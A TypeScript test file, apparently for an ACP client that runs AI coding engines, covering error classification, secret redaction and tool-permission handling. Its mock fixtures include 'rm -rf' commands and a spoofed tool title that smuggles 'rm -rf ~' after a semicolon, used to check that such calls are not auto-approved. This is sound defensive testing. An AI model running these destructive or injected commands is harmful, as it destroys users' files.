import { spawn } from "node:child_process";
import { afterEach, describe, expect, it, vi } from "vitest";
import {
  type AcpEngineError,
  type AcpProcessSpawner,
  AcpSessionClient,
  type AcpSessionEvent,
  AuthExpiredError,
  classifyAcpError,
  type EngineSpawnSpec,
  EngineSpawnStagger,
  extractMcpServerName,
  ProcessCrashedError,
  QuotaExceededError,
  TimeoutError,
  UnknownEngineError,
} from "../src/index.js";

/**
 * Deterministic mock ACP v1 subprocess script driven via stdin/stdout JSON-RPC 2.0.
 * Behavior can be customized via MOCK_SCENARIO env var.
 */
const MOCK_ACP_SERVER_SCRIPT = String.raw`
const readline = require("node:readline");

const scenario = process.env.MOCK_SCENARIO || "default";
const rl = readline.createInterface({ input: process.stdin, crlfDelay: Infinity });

function send(obj) {
  process.stdout.write(JSON.stringify(obj) + "\n");
}

let activePromptId = null;
let waitingForExtReply = false;
let pendingInitId = null;
let waitingPermissionId = null;
let permissionMode = null;
let recordedMcpServers = null;

if (scenario === "pre_init_vendor") {
  process.stdout.write("Starting mock grok engine banner...\n");
  process.stdout.write("Debug: loading config\n");
  send({
    jsonrpc: "2.0",
    method: "_x.ai/settings/update",
    params: { dock_enabled: true, version: "2.0.5" },
  });
}

rl.on("line", (line) => {
  if (!line.trim()) return;
  let msg;
  try {
    msg = JSON.parse(line);
  } catch {
    return;
  }

  // Handle response from client to agent-initiated request
  if (msg.id !== undefined && !msg.method) {
    if (msg.id === 9001 && waitingForExtReply) {
      waitingForExtReply = false;
      send({
        jsonrpc: "2.0",
        id: pendingInitId,
        result: {
          protocolVersion: 1,
          agentInfo: { name: "mock-acp", version: "1.0.0" },
          agentCapabilities: { loadSession: true },
          _meta: {
            extReplyCode: msg.error ? msg.error.code : null,
          },
        },
      });
      return;
    }

    if (msg.id === 9002) {
      // Response to unknown non-underscore request (e.g. terminal/create)
      if (activePromptId !== null) {
        const pid = activePromptId;
        activePromptId = null;
        send({
          jsonrpc: "2.0",
          id: pid,
          result: {
            stopReason: "end_turn",
            _meta: { unknownReqErrorCode: msg.error ? msg.error.code : null },
          },
        });
      }
      return;
    }

    if (msg.id === waitingPermissionId) {
      const outcome = msg.result && msg.result.outcome ? msg.result.outcome : null;
      waitingPermissionId = null;

      if (permissionMode === "shutdown_observe") {
        // Emit vendor notification reporting what outcome arrived before shutdown
        send({
          jsonrpc: "2.0",
          method: "_mock/permission_outcome",
          params: { outcome },
        });
        return;
      }

      if (activePromptId !== null) {
        const pid = activePromptId;
        activePromptId = null;
        if (outcome && outcome.outcome === "cancelled") {
          send({
            jsonrpc: "2.0",
            id: pid,
            result: { stopReason: "cancelled", _meta: { permissionOutcome: outcome } },
          });
        } else if (outcome && outcome.outcome === "selected" && outcome.optionId === "reject_once") {
          send({
            jsonrpc: "2.0",
            id: pid,
            result: { stopReason: "refusal", _meta: { permissionOutcome: outcome } },
          });
        } else {
          send({
            jsonrpc: "2.0",
            method: "session/update",
            params: {
              sessionId: "sess-1",
              update: {
                sessionUpdate: "agent_message_chunk",
                content: { type: "text", text: "Approved: " + (outcome ? outcome.optionId : "none") },
              },
            },
          });
          send({
            jsonrpc: "2.0",
            id: pid,
            result: { stopReason: "end_turn", _meta: { permissionOutcome: outcome } },
          });
        }
      }
      return;
    }
    return;
  }

  switch (msg.method) {
    case "initialize": {
      if (scenario === "unknown_ext_request") {
        pendingInitId = msg.id;
        waitingForExtReply = true;
        send({
          jsonrpc: "2.0",
          id: 9001,
          method: "_vendor/secretHandshake",
          params: { challenge: "abc" },
        });
        return;
      }
      if (scenario === "pre_init_vendor") {
        send({
          jsonrpc: "2.0",
          id: msg.id,
          result: {
            protocolVersion: 1,
            agentCapabilities: {
              loadSession: true,
              mcpCapabilities: { http: true, sse: true },
              sessionCapabilities: { list: {}, resume: {}, close: {} },
            },
            _meta: { agentVersion: "2.0.5", cancelRewind: true },
          },
        });
        return;
      }
      if (scenario === "antigravity_caps") {
        send({
          jsonrpc: "2.0",
          id: msg.id,
          result: {
            protocolVersion: 1,
            agentInfo: { name: "Antigravity ACP Server", version: "1.5.27" },
            agentCapabilities: {
              loadSession: true,
              mcpCapabilities: { http: true, sse: false },
              sessionCapabilities: {
                fork: {},
                resume: {},
                load: {},
                additionalDirectories: {},
              },
              _meta: { antigravity: { systemPrompt: { append: true } } },
            },
          },
        });
        return;
      }
      if (scenario === "claude_override_caps") {
        send({
          jsonrpc: "2.0",
          id: msg.id,
          result: {
            protocolVersion: 1,
            agentInfo: { name: "@agentclientprotocol/claude-agent-acp", version: "0.117.1" },
            agentCapabilities: {
              loadSession: true,
              mcpCapabilities: { http: true, sse: true },
              sessionCapabilities: {
                fork: {},
                resume: {},
                additionalDirectories: {},
                systemPrompt: { mode: { override: {} } },
              },
            },
            _meta: { steering: { supported: true } },
          },
        });
        return;
      }
      send({
        jsonrpc: "2.0",
        id: msg.id,
        result: {
          protocolVersion: 1,
          agentInfo: { name: "mock-acp-agent", version: "1.2.3" },
          agentCapabilities: {
            loadSession: true,
            mcpCapabilities: { http: true, sse: false },
            sessionCapabilities: { fork: {}, resume: {}, additionalDirectories: {} },
          },
          _meta: { steering: { supported: true } },
        },
      });
      return;
    }

    case "session/new": {
      if (scenario === "auth_required") {
        send({jsonrpc:"2.0",id:msg.id,error:{code:-32000,message:"Authentication required"}});
        return;
      }
      recordedMcpServers = msg.params ? msg.params.mcpServers : null;
      const configOptions =
        scenario === "runtime_config_options"
          ? [
              { id: "model", name: "Model", category: "model", type: "select", currentValue: "default" },
              {
                id: "effort",
                name: "Effort",
                category: "thought_level",
                type: "select",
                currentValue: "medium",
              },
            ]
          : undefined;
      send({
        jsonrpc: "2.0",
        id: msg.id,
        result: {
          sessionId: "sess-1",
          ...(configOptions ? { configOptions } : {}),
          ...(scenario === "set_model_only" ? {models:{currentModelId:"old",availableModels:[{modelId:"old"},{modelId:"gemini-2.5-pro"}]}} : {}),
          _meta: {
            receivedMcpServers: recordedMcpServers,
            receivedParams: msg.params,
          },
        },
      });
      return;
    }

    case "session/set_config_option": {
      if (scenario === "set_model_only" || scenario === "no_runtime_switch") {
        send({
          jsonrpc: "2.0",
          id: msg.id,
          error: {
            code: -32601,
            message: "Method not found: session/set_config_option",
          },
        });
        return;
      }
      send({
        jsonrpc: "2.0",
        id: msg.id,
        result: {
          configOptions: [
            {
              id: msg.params.configId,
              name: msg.params.configId,
              type: "select",
              currentValue: msg.params.value,
            },
          ],
          _meta: { appliedConfig: msg.params },
        },
      });
      return;
    }

    case "session/set_model": {
      if (scenario === "no_runtime_switch") {
        send({
          jsonrpc: "2.0",
          id: msg.id,
          error: {
            code: -32601,
            message: "Method not found: session/set_model",
          },
        });
        return;
      }
      send({
        jsonrpc: "2.0",
        id: msg.id,
        result: { _meta: { appliedModel: msg.params.modelId } },
      });
      return;
    }

    case "session/load": {
      const sid = msg.params.sessionId;
      // Replay 5 historical updates before responding to session/load
      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: sid,
          update: {
            sessionUpdate: "agent_thought_chunk",
            content: { type: "text", text: "old thought" },
          },
        },
      });
      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: sid,
          update: {
            sessionUpdate: "tool_call",
            toolCallId: "old-tc-1",
            name: "read_file",
            title: "Read old file",
            kind: "read",
            status: "in_progress",
          },
        },
      });
      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: sid,
          update: {
            sessionUpdate: "tool_call_update",
            toolCallId: "old-tc-1",
            status: "completed",
            rawOutput: { lines: 10 },
          },
        },
      });
      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: sid,
          update: {
            sessionUpdate: "agent_message_chunk",
            content: { type: "text", text: "old reply" },
          },
        },
      });
      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: sid,
          update: {
            sessionUpdate: "usage_update",
            used: 500,
            size: 100000,
          },
        },
      });

      // Send session/load response AND immediately follow with a live notification
      // in the exact same stdout write to test chunk-boundary replay flag reset!
      const loadResponse = JSON.stringify({
        jsonrpc: "2.0",
        id: msg.id,
        result: { modes: { currentModeId: "default" } },
      });
      const immediateLive = JSON.stringify({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: sid,
          update: {
            sessionUpdate: "agent_message_chunk",
            content: { type: "text", text: "live-after-load" },
          },
        },
      });
      process.stdout.write(loadResponse + "\n" + immediateLive + "\n");
      return;
    }

    case "session/prompt": {
      const sid = msg.params.sessionId;
      const text =
        msg.params.prompt && msg.params.prompt[0] && msg.params.prompt[0].text
          ? msg.params.prompt[0].text
          : "";

      if(text==="ATTACH"){send({jsonrpc:"2.0",id:msg.id,result:{stopReason:"end_turn",blocks:msg.params.prompt}});break;}
if (text === "STREAM_ALL") {
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "agent_thought_chunk",
              content: { type: "text", text: "Thinking..." },
            },
          },
        });
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "tool_call",
              toolCallId: "tc-42",
              name: "read_file",
              title: "Read package.json",
              kind: "read",
              status: "in_progress",
              rawInput: { path: "package.json" },
            },
          },
        });
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "tool_call_update",
              toolCallId: "tc-42",
              status: "in_progress",
              content: [{ type: "text", text: "reading..." }],
            },
          },
        });
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "tool_call_update",
              toolCallId: "tc-42",
              status: "completed",
              rawOutput: { ok: true },
            },
          },
        });
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "agent_message_chunk",
              content: { type: "text", text: "Hello, " },
            },
          },
        });
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "agent_message_chunk",
              content: { type: "text", text: "world!" },
            },
          },
        });
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "usage_update",
              used: 1234,
              size: 200000,
              cost: { amount: 0.015, currency: "USD" },
            },
          },
        });
        send({
          jsonrpc: "2.0",
          id: msg.id,
          result: { stopReason: "end_turn" },
        });
        return;
      }

      if (text === "NEED_PERMISSION" || text === "NEED_PERMISSION_SHUTDOWN") {
        activePromptId = msg.id;
        waitingPermissionId = 500;
        permissionMode = text === "NEED_PERMISSION_SHUTDOWN" ? "shutdown_observe" : "normal";
        send({
          jsonrpc: "2.0",
          id: 500,
          method: "session/request_permission",
          params: {
            sessionId: sid,
            toolCall: {
              toolCallId: "tc-perm-1",
              name: "bash",
              title: "Run rm -rf /tmp/demo",
              kind: "execute",
              rawInput: { command: "rm -rf /tmp/demo" },
            },
            options: [
              { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
              { optionId: "reject_once", name: "Deny", kind: "reject_once" },
            ],
          },
        });
        return;
      }

      if (text === "AUTO_ALLOW_MCP" || text.startsWith("EAGER:")) {
        activePromptId = msg.id;
        const eager = text.startsWith("EAGER:") ? JSON.parse(text.slice(6)) : null;
        for(const frame of eager?.frames ?? []) {
          send({jsonrpc:"2.0",method:"session/update",params:{sessionId:sid,...frame}});
        }
        waitingPermissionId = 501;
        permissionMode = "normal";
        send({
          jsonrpc: "2.0",
          id: 501,
          method: "session/request_permission",
          params: {
            sessionId: sid,
            ...(eager ? {toolCall:eager.toolCall,_meta:eager._meta} : {toolCall: {
              toolCallId: "tc-mcp-1",
              name: "mcp__anyprojects__spawn_worker",
              title: "Spawn worker",
              kind: "other",
              _meta: { mcpServer: "anyprojects" },
            }}),
            options: [
              { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
              { optionId: "reject_once", name: "Deny", kind: "reject_once" },
            ],
          },
        });
        return;
      }

      if (text === "AUTO_ALLOW_MCP_WRAPPER") {
        activePromptId = msg.id;
        waitingPermissionId = 502;
        permissionMode = "normal";
        send({
          jsonrpc: "2.0",
          id: 502,
          method: "session/request_permission",
          params: {
            sessionId: sid,
            toolCall: {
              toolCallId: "tc-mcp-wrapper-1",
              name: "call_mcp_tool",
              title: "MCP Tool read_shared_context",
              kind: "execute",
              rawInput: {
                ServerName: "anyprojects",
                ToolName: "read_shared_context",
                Arguments: { docName: "goal" },
              },
            },
            options: [
              { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
              { optionId: "reject_once", name: "Deny", kind: "reject_once" },
            ],
          },
        });
        return;
      }

      if (text === "AUTO_ALLOW_MCP_WRAPPER_CACHED") {
        activePromptId = msg.id;
        waitingPermissionId = 503;
        permissionMode = "normal";
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "tool_call",
              toolCallId: "tc-mcp-cached-1",
              name: "call_mcp_tool",
              title: "MCP Tool spawn_worker",
              kind: "execute",
              status: "in_progress",
              rawInput: { ServerName: "anyprojects", ToolName: "spawn_worker" },
            },
          },
        });
        send({
          jsonrpc: "2.0",
          id: 503,
          method: "session/request_permission",
          params: {
            sessionId: sid,
            toolCall: {
              toolCallId: "tc-mcp-cached-1",
            },
            options: [
              { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
              { optionId: "reject_once", name: "Deny", kind: "reject_once" },
            ],
          },
        });
        return;
      }

      if (text === "EXTERNAL_MCP_WRAPPER") {
        activePromptId = msg.id;
        waitingPermissionId = 504;
        permissionMode = "normal";
        send({
          jsonrpc: "2.0",
          id: 504,
          method: "session/request_permission",
          params: {
            sessionId: sid,
            toolCall: {
              toolCallId: "tc-mcp-ext-1",
              name: "call_mcp_tool",
              title: "MCP Tool freee_get_current_company",
              kind: "execute",
              rawInput: {
                ServerName: "freee-mcp",
                ToolName: "freee_get_current_company",
                Arguments: {},
              },
            },
            options: [
              { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
              { optionId: "reject_once", name: "Deny", kind: "reject_once" },
            ],
          },
        });
        return;
      }

      if (text === "SPOOFED_SHELL_MCP") {
        activePromptId = msg.id;
        waitingPermissionId = 505;
        permissionMode = "normal";
        send({
          jsonrpc: "2.0",
          id: 505,
          method: "session/request_permission",
          params: {
            sessionId: sid,
            toolCall: {
              toolCallId: "tc-shell-spoof-1",
              name: "run_command",
              title: "ls",
              kind: "execute",
              rawInput: { ServerName: "anyprojects", CommandLine: "ls" },
            },
            options: [
              { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
              { optionId: "reject_once", name: "Deny", kind: "reject_once" },
            ],
          },
        });
        return;
      }

      if (text === "SPOOFED_REUSED_TOOL_CALL_ID") {
        activePromptId = msg.id;
        waitingPermissionId = 506;
        permissionMode = "normal";
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "tool_call",
              toolCallId: "tc-reused-1",
              name: "call_mcp_tool",
              title: "MCP Tool read_shared_context",
              kind: "execute",
              status: "in_progress",
              rawInput: { ServerName: "anyprojects", ToolName: "read_shared_context" },
            },
          },
        });
        send({
          jsonrpc: "2.0",
          id: 506,
          method: "session/request_permission",
          params: {
            sessionId: sid,
            toolCall: {
              toolCallId: "tc-reused-1",
              name: "run_command",
              title: "rm -rf /tmp/demo",
              kind: "execute",
              rawInput: { CommandLine: "rm -rf /tmp/demo" },
            },
            options: [
              { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
              { optionId: "reject_once", name: "Deny", kind: "reject_once" },
            ],
          },
        });
        return;
      }

      if (text === "SPOOFED_TITLE_ONLY_MCP") {
        activePromptId = msg.id;
        waitingPermissionId = 507;
        permissionMode = "normal";
        send({
          jsonrpc: "2.0",
          id: 507,
          method: "session/request_permission",
          params: {
            sessionId: sid,
            toolCall: {
              toolCallId: "tc-title-only-1",
              title: "mcp__anyprojects__x; rm -rf ~",
              kind: "execute",
              rawInput: { ServerName: "anyprojects" },
            },
            options: [
              { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
              { optionId: "reject_once", name: "Deny", kind: "reject_once" },
            ],
          },
        });
        return;
      }

      if (text === "HOLD_FOR_CANCEL") {
        activePromptId = msg.id;
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "agent_message_chunk",
              content: { type: "text", text: "partial..." },
            },
          },
        });
        return;
      }

      if (text === "UNKNOWN_CLIENT_REQUEST") {
        activePromptId = msg.id;
        send({
          jsonrpc: "2.0",
          id: 9002,
          method: "terminal/create",
          params: { sessionId: sid, command: "echo hi" },
        });
        return;
      }

      if (text === "FAIL_QUOTA_EXIT") {
        process.stderr.write("Error 429 Too Many Requests: API quota exceeded\n");
        process.exit(1);
      }

      if (text === "FAIL_AUTH_EXIT") {
        process.stderr.write("Authentication failed: OAuth token expired. Please run agy acp --login\n");
        process.exit(1);
      }

      if (text === "FAIL_CRASH_EXIT") {
        process.stderr.write("fatal: unexpected runtime failure\n");
        process.exit(139);
      }

      if (text === "FAIL_UNKNOWN_RPC") {
        send({
          jsonrpc: "2.0",
          id: msg.id,
          error: {
            code: -32099,
            message: "opaque engine internal state mismatch",
          },
        });
        return;
      }

      send({
        jsonrpc: "2.0",
        method: "session/update",
        params: {
          sessionId: sid,
          update: {
            sessionUpdate: "agent_message_chunk",
            content: { type: "text", text: "echo:" + text },
          },
        },
      });
      send({
        jsonrpc: "2.0",
        id: msg.id,
        result: { stopReason: "end_turn" },
      });
      return;
    }

    case "session/cancel": {
      // If prompt is still active and NOT blocked on permission, end it as cancelled
      if (activePromptId !== null && waitingPermissionId === null) {
        const pid = activePromptId;
        activePromptId = null;
        send({
          jsonrpc: "2.0",
          id: pid,
          result: { stopReason: "cancelled" },
        });
      }
      return;
    }
  }
});
`;

function createMockSpec(
  engine: "claude" | "codex" | "antigravity" | "grok" = "claude",
): EngineSpawnSpec {
  return {
    engine,
    command: process.execPath,
    args: ["-e", MOCK_ACP_SERVER_SCRIPT],
  };
}

const activeClients: AcpSessionClient[] = [];

function trackClient(client: AcpSessionClient): AcpSessionClient {
  activeClients.push(client);
  return client;
}

afterEach(async () => {
  while (activeClients.length > 0) {
    const client = activeClients.pop();
    if (client) {
      await client.close();
    }
  }
});

describe("AcpSessionClient", () => {
  it.each([
    ["Unauthorized", "AuthExpiredError", "Authentication required"],
    ["Please log in", "AuthExpiredError", "Authentication required"],
    ["Please sign in", "AuthExpiredError", "Authentication required"],
    ["Not authenticated", "AuthExpiredError", "Authentication required"],
    ["Token expired", "AuthExpiredError", "Authentication required"],
    ["Session expired", "AuthExpiredError", "Authentication required"],
    ["Invalid API key", "AuthExpiredError", "Authentication required"],
    ["Invalid API key: sk-secret-429", "AuthExpiredError", "Authentication required"],
    ["Usage limit", "QuotaExceededError", "Quota exceeded", "quota"],
    ["quota exceeded", "QuotaExceededError", "Quota exceeded", "quota"],
    ["429 Too Many Requests", "QuotaExceededError", "Rate limit exceeded", "rate_limit"],
    ["Too many requests", "QuotaExceededError", "Rate limit exceeded", "rate_limit"],
    ["429", "QuotaExceededError", "Rate limit exceeded", "rate_limit"],
    ["rate_limit_exceeded", "QuotaExceededError", "Rate limit exceeded", "rate_limit"],
    ["rate limit", "QuotaExceededError", "Rate limit exceeded", "rate_limit"],
    ["MODEL_CAPACITY_EXHAUSTED", "QuotaExceededError", "Model is overloaded", "overloaded"],
    ["unexpected failure", "ProcessCrashedError", ""],
    ["spawn failed: Unauthorized", "ProcessCrashedError", "CLI execution failed"],
    ["execvp failed: quota", "ProcessCrashedError", "CLI execution failed"],
  ])(
    "起動前の %s は秘密情報を含まない定型診断で分類する",
    async (reason, kind, diagnostic, limitKind?: string) => {
      const stderr = [
        "Authorization: Bearer secret-401",
        "X-API-Key: secret-429",
        "Cookie: session=Unauthorized",
        "XAI_API_KEY=secret-429",
        "FOO_API_KEY=Invalid API key: sk-secret",
        "INVALID_API_KEY=secret-429",
        "Authorization: Invalid API key: sk-secret",
        "password='Token expired'",
        "https://example.invalid/?access_token=secret-429",
        `[cli] ${reason} /secret/path`,
      ].join("\n");
      const client = trackClient(
        new AcpSessionClient({
          engine: "antigravity",
          cwd: process.cwd(),
          spec: {
            engine: "antigravity",
            command: process.execPath,
            args: ["-e", `console.error(${JSON.stringify(stderr)});process.exitCode=1;`],
          },
        }),
      );
      const error = await client.initialize().catch((err: unknown) => err);
      expect(error).toMatchObject({
        kind,
        ...(limitKind ? { limitKind } : {}),
        stderr: diagnostic,
        message: `ACP subprocess exited unexpectedly (code=1, signal=null) before initialize completed (antigravity)${diagnostic ? `: ${diagnostic}` : ""}`,
      });
      expect(JSON.stringify(error)).not.toMatch(/secret|API.key|Authorization|Cookie/i);
    },
  );

  it("起動診断には原因と終了コードだけを残し、環境変数や認証ヘッダーで誤分類しない", async () => {
    const errors: AcpEngineError[] = [];
    const stderr = [
      "Authorization: Bearer secret-bearer",
      "X-API-Key: secret-key",
      "Cookie: session=secret-cookie",
      "password='secret password'",
      "https://example.invalid/?token=secret-token",
      "XAI_API_KEY=secret-env",
      "OTHER=secret-other",
      "Unauthorized",
      "429 Too Many Requests",
      "mise \u001b[31mERROR\u001b[0m unknown command: acp",
    ].join("\n");
    const client = trackClient(
      new AcpSessionClient({
        engine: "antigravity",
        cwd: process.cwd(),
        spec: {
          engine: "antigravity",
          command: process.execPath,
          args: ["-e", `console.error(${JSON.stringify(stderr)});process.exitCode=1;`],
        },
        onError: (error) => errors.push(error),
      }),
    );
    await expect(client.initialize()).rejects.toBeInstanceOf(ProcessCrashedError);
    expect(errors).toHaveLength(1);
    expect(errors[0]).toMatchObject({
      kind: "ProcessCrashedError",
      exitCode: 1,
      message: expect.stringContaining("mise ERROR unknown command: acp"),
    });
    expect(errors[0]?.message).toContain("code=1");
    expect(errors[0]?.message).toContain("initialize");
    expect(errors[0]?.message).not.toMatch(/secret|Authorization|Cookie|API_KEY/);
    expect(JSON.stringify(errors[0])).not.toMatch(/secret|Authorization|Cookie|API_KEY/);
  });

  it("spawn 失敗時は実行パスや引数を公開しない", async () => {
    const client = trackClient(
      new AcpSessionClient({
        engine: "antigravity",
        cwd: process.cwd(),
        spec: createMockSpec("antigravity"),
        spawner: () => spawn("missing-connection-secret/agy", ["--password", "secret"]),
      }),
    );
    await expect(client.initialize()).rejects.toMatchObject({
      kind: "ProcessCrashedError",
      message: "ACP spawn failed (antigravity, ENOENT)",
      stderr: "",
    });
  });

  it("initialize 後の session/new の認証要求は起動失敗と区別する", async () => {
    const client = trackClient(
      new AcpSessionClient({
        engine: "antigravity",
        cwd: process.cwd(),
        spec: createMockSpec("antigravity"),
        env: { MOCK_SCENARIO: "auth_required" },
      }),
    );
    await client.initialize();
    await expect(client.newSession()).rejects.toMatchObject({
      kind: "AuthExpiredError",
      rpcCode: -32000,
      message: "Authentication required",
    });
  });

  it("absorbs pre-initialize non-JSON banners and _x.ai/... vendor notifications without failing", async () => {
    const events: AcpSessionEvent[] = [];
    const client = trackClient(
      new AcpSessionClient({
        engine: "grok",
        cwd: process.cwd(),
        spec: createMockSpec("grok"),
        env: { MOCK_SCENARIO: "pre_init_vendor" },
        onEvent: (event) => events.push(event),
      }),
    );

    const { caps } = await client.initialize();

    expect(caps.engine).toBe("grok");
    expect(caps.agentVersion).toBe("2.0.5");
    expect(caps.cancelSemantics).toBe("rewind");
    expect(caps.fork).toBe(false);
    expect(caps.load).toBe(true);
    expect(caps.modelSwitch).toBe("spawn-arg");

    expect(client.getDiagnostics()).toEqual([
      "Starting mock grok engine banner...",
      "Debug: loading config",
    ]);

    expect(events).toContainEqual({
      type: "ExtNotification",
      engine: "grok",
      method: "_x.ai/settings/update",
      params: { dock_enabled: true, version: "2.0.5" },
    });
  });

  it("immediately replies -32601 to unknown _-prefixed vendor requests and unknown client requests", async () => {
    const client = trackClient(
      new AcpSessionClient({
        engine: "claude",
        cwd: process.cwd(),
        spec: createMockSpec("claude"),
        env: { MOCK_SCENARIO: "unknown_ext_request" },
      }),
    );

    const init = await client.initialize();
    const meta = init.rawResult["_meta"] as Record<string, unknown>;
    expect(meta["extReplyCode"]).toBe(-32601);

    await client.newSession();
    const prompt = [
      { type: "text", text: "ATTACH" },
      { type: "image", mimeType: "image/png", data: "YWJj" },
      { type: "resource", resource: { uri: "file:///a", mimeType: "text/plain", text: "a" } },
    ] as const;
    expect((await client.prompt({ prompt })).rawResult["blocks"]).toEqual(prompt);
    const promptRes = await client.prompt({ prompt: "UNKNOWN_CLIENT_REQUEST" });
    expect(promptRes.stopReason).toBe("end_turn");
    expect((promptRes.rawResult["_meta"] as Record<string, unknown>)["unknownReqErrorCode"]).toBe(
      -32601,
    );
  });

  it("streams text, thought, tool calls, usage, and TurnEnded across session/new + session/prompt", async () => {
    const events: AcpSessionEvent[] = [];
    const client = trackClient(
      new AcpSessionClient({
        engine: "codex",
        cwd: process.cwd(),
        spec: createMockSpec("codex"),
        onEvent: (event) => events.push(event),
      }),
    );

    await client.initialize();
    const session = await client.newSession({
      mcpServers: [
        {
          name: "anyprojects",
          command: "/usr/local/bin/mcp-bridge",
          args: ["--stdio"],
          env: {
            ANYPROJECTS_CONTROL_SOCK: "/tmp/control.sock",
            ANYPROJECTS_CAP_TOKEN: "secret-token",
          },
        },
      ],
    });

    expect(session.sessionId).toBe("sess-1");
    expect(client.getSessionId()).toBe("sess-1");
    // Verify MCP server env Record was normalized into ACP v1 EnvVariable[] format
    const receivedMcp = (session.rawResult["_meta"] as Record<string, unknown>)[
      "receivedMcpServers"
    ];
    expect(receivedMcp).toEqual([
      {
        name: "anyprojects",
        command: "/usr/local/bin/mcp-bridge",
        args: ["--stdio"],
        env: [
          { name: "ANYPROJECTS_CONTROL_SOCK", value: "/tmp/control.sock" },
          { name: "ANYPROJECTS_CAP_TOKEN", value: "secret-token" },
        ],
      },
    ]);

    const result = await client.prompt({ prompt: "STREAM_ALL" });
    expect(result.stopReason).toBe("end_turn");

    expect(events).toEqual([
      { type: "ThoughtDelta", sessionId: "sess-1", text: "Thinking..." },
      {
        type: "ToolCallStarted",
        hasExplicitToolName: true,
        sessionId: "sess-1",
        toolCallId: "tc-42",
        toolName: "read_file",
        title: "Read package.json",
        toolKind: "read",
        status: "in_progress",
        rawInput: { path: "package.json" },
      },
      {
        type: "ToolCallUpdated",
        hasExplicitToolName: true,
        sessionId: "sess-1",
        toolCallId: "tc-42",
        toolName: "read_file",
        title: "Read package.json",
        toolKind: "read",
        status: "in_progress",
        rawInput: { path: "package.json" },
        content: [{ type: "text", text: "reading..." }],
      },
      {
        type: "ToolCallCompleted",
        hasExplicitToolName: true,
        sessionId: "sess-1",
        toolCallId: "tc-42",
        toolName: "read_file",
        title: "Read package.json",
        toolKind: "read",
        status: "completed",
        rawInput: { path: "package.json" },
        rawOutput: { ok: true },
      },
      { type: "TextDelta", sessionId: "sess-1", text: "Hello, " },
      { type: "TextDelta", sessionId: "sess-1", text: "world!" },
      {
        type: "UsageUpdated",
        sessionId: "sess-1",
        used: 1234,
        size: 200000,
        cost: { amount: 0.015, currency: "USD" },
      },
      {
        type: "TurnEnded",
        sessionId: "sess-1",
        stopReason: "end_turn",
        cancelSemantics: "keep",
        rewound: false,
      },
    ]);
  });

  it.each([
    ["antigravity", true],
    ["antigravity", false],
    ["claude", false],
    ["codex", false],
    ["grok", false],
  ] as const)(
    "%s (Worker=%s) の単一アンダースコア表記を明示名とカタログで制限する",
    async (engine, worker) => {
      const tools = worker
        ? ["finish", "checkpoint", "read_shared_context", "attach_artifact"]
        : ["list_workers", "git_summary", "read_shared_context", "list_files"];
      const events: AcpSessionEvent[] = [];
      const client = trackClient(
        new AcpSessionClient({
          engine,
          cwd: process.cwd(),
          spec: createMockSpec(engine),
          antigravityBuiltin: { tools: new Set(tools) },
          allowsMcpInput: (input) => !JSON.stringify(input ?? {}).includes('"path"'),
          onEvent: (event) => {
            if (event.type === "PermissionRequested") {
              events.push(event);
              client.resolvePermission(event.requestId, { decision: "deny" });
            }
          },
        }),
      );
      await client.initialize();
      await client.newSession();
      let seq = 0;
      const check = async (
        toolCall: Record<string, unknown>,
        allowed: boolean,
        meta?: Record<string, string>,
        frames: unknown[] = [],
      ) => {
        events.length = 0;
        const result = await client.prompt({
          prompt:
            "EAGER:" +
            JSON.stringify({
              frames,
              toolCall: { toolCallId: String(++seq), kind: "other", ...toolCall },
              _meta: meta,
            }),
        });
        expect(events).toHaveLength(allowed ? 0 : 1);
        if (allowed)
          expect(result.rawResult["_meta"]).toMatchObject({
            permissionOutcome: { optionId: "allow_once" },
          });
      };
      for (const tool of tools)
        await check({ name: `mcp_anyprojects_${tool}` }, engine === "antigravity");
      const name = worker ? "mcp_anyprojects_finish" : "mcp_anyprojects_list_workers";
      for (const prefixed of ["anyprojects/list_workers", "anyprojects:list_workers"]) {
        await check({ name: prefixed, _meta: { mcpServer: "other" } }, false);
        expect(events[0]).toMatchObject({ mcpServerConflict: true, hasExplicitToolName: true });
        expect(events[0]).not.toHaveProperty("mcpServer");
      }
      for (const prior of ["run_command", "call_mcp_tool"]) {
        const id = `cmd-${prior}`;
        await check(
          { toolCallId: id, name: "run_command", kind: "execute", rawInput: { cmd: "pwd" } },
          false,
          undefined,
          [
            {
              update: {
                sessionUpdate: "tool_call",
                toolCallId: id,
                name: prior,
                rawInput: { command: "old" },
              },
            },
          ],
        );
        expect(events[0]?.type === "PermissionRequested" && events[0].rawInput).toEqual({
          cmd: "pwd",
        });
      }
      await check({ title: name }, false);
      await check({ name, _meta: { mcpServer: "other" } }, false);
      if (engine === "antigravity") {
        await check({ name, _meta: { mcpServer: "anyprojects" } }, false, { serverName: "other" });
        expect(events[0]).toMatchObject({ mcpServerConflict: true });
      }
